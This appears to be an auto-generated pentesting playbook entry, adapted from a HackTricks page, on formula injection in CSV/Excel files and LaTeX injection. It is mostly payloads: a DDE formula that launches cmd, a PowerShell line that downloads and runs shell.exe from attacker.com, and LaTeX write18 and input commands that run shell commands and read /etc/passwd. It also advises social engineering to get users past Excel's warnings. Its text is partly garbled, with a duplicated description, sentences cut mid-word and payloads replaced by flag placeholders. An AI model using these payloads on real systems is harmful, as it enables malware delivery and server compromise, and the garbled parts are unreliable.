# Formula/CSV/Doc/LaTeX/GhostScript Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1F65FA0EA8F58445`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/formula-csv-doc-latex-ghostscript-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/formula-csv-doc-latex-ghostscript-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

If your input is being reflected inside CSV files (or any other file that is probably going to be opened by Excel), you maybe able to put Excel formulas that will be executed when the user opens the file or when the user clicks on some link inside the excel sheet. {% hint style="danger" %} Nowadays Excel will alert (several times) the user when something is loaded from outside the Excel in order to prevent him to from malicious action. Therefore, special effort on Social Engineering must be applied to he final payload. {% endhint %}

## Concept

If your input is being reflected inside CSV files (or any other file that is probably going to be opened by Excel), you maybe able to put Excel formulas that will be executed when the user opens the file or when the user clicks on some link inside the excel sheet. {% hint style="danger" %} Nowadays Excel will alert (several times) the user when something is loaded from outside the Excel in order to prevent him to from malicious action. Therefore, special effort on Social Engineering must be applied to he final payload. {% endhint %}

## Objective

Reproduce the documented solution for Formula/CSV/Doc/LaTeX/GhostScript Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- RCE
- RCE (command 2)
- Read file
- Command execution

## Tools

wget, strings, file

## Phases

### exploitation: RCE

Check the original post for further details. In specific configurations or older versions of Excel, a feature called Dynamic Data Exchange (DDE) can be exploited for executing arbitrary commands. To leverage this, the following settings must be enabled: Navigate to File → Options → Trust Center → Trust Center Settings → External Content, and enable Dynamic Data Exchange Server Launch. When a spreadsheet with the malicious payload is opened (and if the user accepts the warnings), the payload is e

Documented artifact:
=cmd|' /C calc'!xxx

### exploitation: RCE (command 2)

Check the original post for further details. In specific configurations or older versions of Excel, a feature called Dynamic Data Exchange (DDE) can be exploited for executing arbitrary commands. To leverage this, the following settings must be enabled: Navigate to File → Options → Trust Center → Trust Center Settings → External Content, and enable Dynamic Data Exchange Server Launch. When a spreadsheet with the malicious payload is opened (and if the user accepts the warnings), the payload is e

```bash
=cmd|' /C powershell Invoke-WebRequest "http://www.attacker.com/shell.exe" -OutFile "$env:Temp\shell.exe"; Start-Process "$env:Temp\shell.exe"'!A1
```

### analysis: Read file

You might need to adjust injection with wrappers as \[ or $.

```bash
\<REDACTED_FLAG>
\<REDACTED_FLAG> # load .tex file
\<REDACTED_FLAG>
\<REDACTED_FLAG>
\<REDACTED_FLAG>
```

### analysis: Command execution

The input of the command will be redirected to stdin, use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters

```bash
\immediate\<REDACTED_FLAG>
\<REDACTED_FLAG>

\input{|"/bin/hostname"}
\input{|"extractbb /etc/passwd > /tmp/b.tex"}

# allowed mpost command RCE
\<REDACTED_FLAG>\<REDACTED_FLAG>
\immediate\write18{mpost -ini "-tex=bash -c (id;uname${IFS}-sm)>/tmp/pwn" "x.mp"}
\<REDACTED_FLAG>

# If mpost is not allowed there are other commands you might be able to execute
## Just get the version
\input{|"bibtex8 --version > /tmp/b.tex"}
## Search the file pdfetex.ini
\input{|"kpsewhich pdfetex.ini > /tmp/b.tex"}
## Get env var value
\input{|"kpsewhich -expand-var=$HOSTNAME > /tmp/b.tex"}
## Get the value of shell_escape_commands without needing to read pdfetex.ini
\input{|"kpsewhich --var-value=shell_escape_commands > /tmp/b.tex"}
```

### analysis: Command execution  (command 2)

The input of the command will be redirected to stdin, use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters

```bash
\immediate\<REDACTED_FLAG>
\<REDACTED_FLAG>
```

### analysis: Command execution  (command 3)

The input of the command will be redirected to stdin, use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters

```bash
\input|ls|base4
\input{|"/bin/hostname"}
```

### analysis: Cross Site Scripting

From @EdOverflow

```bash
\<REDACTED_FLAG>
\<REDACTED_FLAG>{placeholder}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/formula-csv-doc-latex-ghostscript-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/formula-csv-doc-latex-ghostscript-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
